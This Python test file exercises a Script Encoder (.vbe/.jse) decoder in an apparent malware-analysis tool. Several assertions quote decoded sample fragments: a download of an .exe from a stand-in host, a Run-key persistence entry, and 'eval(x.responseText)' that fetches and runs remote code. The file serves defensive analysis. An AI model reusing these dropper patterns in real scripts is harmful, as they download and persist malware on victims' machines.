"""Own Script Encoder decoder (parsers/script_encoder.py)."""

from __future__ import annotations

import base64
import random
from pathlib import Path

from docutracex.parsers import javascript
from docutracex.parsers import script_encoder as se

ROOT = Path(__file__).resolve().parent.parent
VBE = ROOT / "samples" / "vbscript" / "sample_encoded_dropper.vbe"
JSE = ROOT / "samples" / "javascript" / "sample_encoded_loader.jse"


def test_round_trip_with_escapes_and_non_ascii() -> None:
    plain = 'If a <> b Then MsgBox "@ <x>"\r\n\tWScript.Echo "año 2026-0187"\x01\r\n'
    enc = se.encode(plain)
    assert enc.startswith("#@~^") and enc.endswith("==^#~@")
    assert "@!" in enc and "@*" in enc and "@$" in enc and "@#@&" in enc and "ñ" in enc
    (b,) = se.decode_blocks(enc)
    assert b["code"] == plain and b["length_ok"] and b["checksum_ok"]


def test_every_block_of_a_page_and_text_around() -> None:
    page = ("<html><script language=\"VBScript.Encode\">" + se.encode("MsgBox 1") + "</script>"
            "<script language=\"JScript.Encode\">" + se.encode("var u = 'http://cdn-update.example.net/a';")
            + "</script></html>")
    blocks = se.decode_blocks(page)
    assert [b["code"] for b in blocks] == ["MsgBox 1", "var u = 'http://cdn-update.example.net/a';"]
    assert se.decode("no marker here") == ""


def test_samples_decode() -> None:
    vbe = se.decode(VBE.read_bytes().decode("latin-1"))
    assert 'x.Open "GET", "http://cdn-update.example.net/files/factura_2026-0187.exe", False' in vbe
    assert "CurrentVersion\\Run\\FacturaSync" in vbe
    jse = se.decode(JSE.read_bytes().decode("latin-1"))
    assert "https://billing-portal.example/f/2026-0187.js" in jse and "203.0.113.47" in jse


def test_damaged_input_never_raises() -> None:
    enc = VBE.read_bytes().decode("latin-1")
    rnd = random.Random(187)
    for _ in range(200):
        s = list(enc)
        for _k in range(rnd.randint(1, 10)):
            s[rnd.randrange(len(s))] = chr(rnd.randrange(256))
        for b in se.decode_blocks("".join(s)):
            assert isinstance(b["code"], str)
    assert se.decode_blocks("#@~^!!!!!!==abc######==^#~@") == []


def test_what_the_tables_decode() -> None:
    """Checked against the original decode-vbe.py before it was retired: the same in 5,000 texts."""
    every = "".join(chr(c) for c in range(32, 127)) + "\t"
    for shift in range(64):                       # every character at every step of the cycle
        plain = "x" * shift + every
        assert se.decode_text(se.encode_text(plain)) == plain
    manual = base64.b64decode("I0B+XkRnQUFBQT09XGtvJEs2LEpDf1ZeR0pxQVFBQUE9PV4jfkA=").decode("latin-1")     # the example of its manual
    assert se.decode(manual) == 'MsgBox "Hello"'


def test_engines_use_the_own_decoder() -> None:
    got = javascript.decode_encoded(VBE)
    assert "MSXML2.XMLHTTP" in got["code"] and got["checksum_ok"] is True and got["blocks"] == 1
    assert "eval(x.responseText)" in javascript._decode_jse(JSE)
